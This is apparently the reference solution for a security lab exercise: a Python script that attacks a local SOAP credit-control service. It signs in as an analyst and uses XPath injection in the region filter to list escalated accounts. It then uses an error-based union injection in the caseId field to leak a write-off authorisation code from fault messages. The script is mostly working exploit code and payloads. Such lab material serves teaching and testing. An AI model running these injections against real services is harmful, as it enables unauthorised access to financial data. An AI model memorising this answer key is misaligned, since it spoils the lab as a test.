#!/usr/bin/env python3
"""SOAP-INS-02 · Credit control escalation to a write-off authorisation. Reference solution.

Chain: the Credit control page (analysts only) links a SOAP service; its overdue-accounts list is widened to show
the accounts escalated to the Credit Committee with their case numbers (basic injection); an escalated account's
credit file gives its credit review reference; with both, the escalation summary's fault detail returns the
Credit Committee's write-off authorisation (error-based injection).
Python 3 standard library only. Usage: python3 solution.py --url http://127.0.0.1:8780 --password '<password>'
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

ANALYST = "leo.martins"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
# The authorisation's code, as the objective names it (/crm/credit-control/writeoffs/authorisation/@code).
TARGET = "/crm/credit-control/writeoffs/authorisation/@code"


def log(message):
    print(message, file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": "SOAP-INS-02", **fields}))
    sys.exit(0 if ok else 1)


def esc(text):
    return text.replace("&", "&amp;").replace("<", "&lt;")


class Portal:
    def __init__(self, base, password):
        self.base = base.rstrip("/")
        self.password = password
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def http(self, path, data=None, headers=None):
        req = urllib.request.Request(self.base + path, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        try:
            with self.opener.open(req, timeout=30) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def sign_in(self, username):
        status, page = self.http("/login")
        csrf = re.search(r'name="csrf_token" value="([^"]+)"', page)
        if not csrf:
            finish(False, reason=f"no sign-in form (HTTP {status})")
        form = urllib.parse.urlencode({"username": username, "password": self.password,
                                       "csrf_token": csrf.group(1)}).encode()
        status, page = self.http("/login", form, {"Content-Type": "application/x-www-form-urlencoded"})
        if status != 200 or 'name="password"' in page:
            finish(False, reason=f"could not sign in as {username}")

    def api_token(self, username):
        body = (f"<tokenRequest><username>{username}</username><password>{esc(self.password)}</password>"
                "<name>collections</name></tokenRequest>").encode()
        status, text = self.http("/api/auth/token", body, {"Content-Type": "application/xml"})
        token = re.search(r'token="([^"]+)"', text)
        if status != 200 or not token:
            finish(False, reason=f"could not get an API token for {username} (HTTP {status})")
        return token.group(1)


class Service:
    """A SOAP 1.1 service described by its WSDL."""

    def __init__(self, portal, address, wsdl, token):
        self.portal, self.address, self.token = portal, address, token
        self.ns = re.search(r'targetNamespace="([^"]+)"', wsdl).group(1)
        self.actions = {name: action for action, name in re.findall(r'soapAction="([^"#]+#(\w+))"', wsdl)}

    def call(self, operation, fields):
        inner = "".join(f"<cc:{k}>{esc(v)}</cc:{k}>" for k, v in fields.items())
        envelope = (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="{SOAP11}"><soap:Body>'
                    f'<cc:{operation} xmlns:cc="{self.ns}">{inner}</cc:{operation}></soap:Body></soap:Envelope>')
        return self.portal.http(self.address, envelope.encode(),
                                {"Content-Type": "text/xml; charset=utf-8",
                                 "SOAPAction": f'"{self.actions[operation]}"',
                                 "Authorization": f"Bearer {self.token}"})[1]


def fault(text):
    found = re.search(r"<faultstring>(.*?)</faultstring>", text, re.S)
    return found.group(1) if found else ""


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", default="http://127.0.0.1:8780")
    ap.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = ap.parse_args()
    if not args.password:
        print("Give the lab account password with --password or LAB_ACCOUNT_PASSWORD.", file=sys.stderr)
        sys.exit(2)
    portal = Portal(args.url, args.password)

    # 1. Way in: the Credit control page, which only analysts see, links the collections system's SOAP service.
    portal.sign_in(ANALYST)
    status, page = portal.http("/customers/credit-control")
    link = re.search(r'href="(/soap/[A-Za-z]+)\?wsdl"', page)
    if status != 200 or not link:
        finish(False, reason=f"the Credit control page does not link a service (HTTP {status})")
    address = link.group(1)
    status, wsdl = portal.http(address + "?wsdl")
    service = Service(portal, address, wsdl, portal.api_token(ANALYST))
    log(f"way in: {address} with {sorted(service.actions)}")

    # 2. Basic injection: the region closes its literal; escalated accounts and their case numbers appear.
    normal = service.call("ListOverdueAccounts", {"region": "UKI"})
    widened = service.call("ListOverdueAccounts", {"region": "x' or 'a'='a' or 'a'='"})
    cases = re.findall(r'<cc:account customerId="(C-\d{5})">(?:(?!</cc:account>).)*?<cc:caseId>([^<]+)</cc:caseId>',
                       widened, re.S)
    log(f"UKI: {re.search(r'<cc:count>(\d+)', normal).group(1) if '<cc:count>' in normal else fault(normal)}; "
        f"widened: {re.search(r'<cc:count>(\d+)', widened).group(1) if '<cc:count>' in widened else fault(widened)}")
    if not cases:
        finish(False, reason="the region filter cannot be widened (" + (fault(widened) or "no escalated accounts")
               + "): the injection is blocked")
    log(f"escalated accounts: {cases}")

    # 3. Page: the escalated account's credit file gives its credit review reference.
    customer, case = cases[-1]
    status, credit_file = portal.http(f"/customers/credit-control/{customer}")
    reference = re.search(r'<dt>Reference</dt><dd class="mono">([^<]+)</dd>', credit_file)
    if status != 200 or not reference:
        finish(False, reason=f"no credit review reference in the credit file of {customer}")
    reference = reference.group(1).strip()
    log(f"{customer}: case {case}, credit review {reference}")
    summary = service.call("GetEscalationSummary", {"caseId": case, "creditRef": reference})
    if "<cc:GetEscalationSummaryResponse" not in summary:
        finish(False, reason="the escalation summary refused the case: " + fault(summary))

    # 4. Error-based: after the case number, the rest of caseId reaches the exposure query; a quote shows JAXP's
    #    message, and a union whose node is not an amount is quoted in the AmountConversionFault.
    quote = service.call("GetEscalationSummary", {"caseId": case + "'", "creditRef": reference})
    log("quote: " + (re.search(r"<cc:message>([^<]*)", quote).group(1) if "<cc:message>" in quote else fault(quote)))
    payload = f"{case}' and 1=0] | {TARGET} | /x[@y='"
    leaked = service.call("GetEscalationSummary", {"caseId": payload, "creditRef": reference})
    value = re.search(r"<cc:value>([^<]+)</cc:value>", leaked)
    if not value:
        finish(False, reason="no value in the fault detail: " + (fault(leaked) or leaked[:200]))
    finish(True, case=case, credit_review=reference, writeoff_authorisation=value.group(1))


if __name__ == "__main__":
    main()
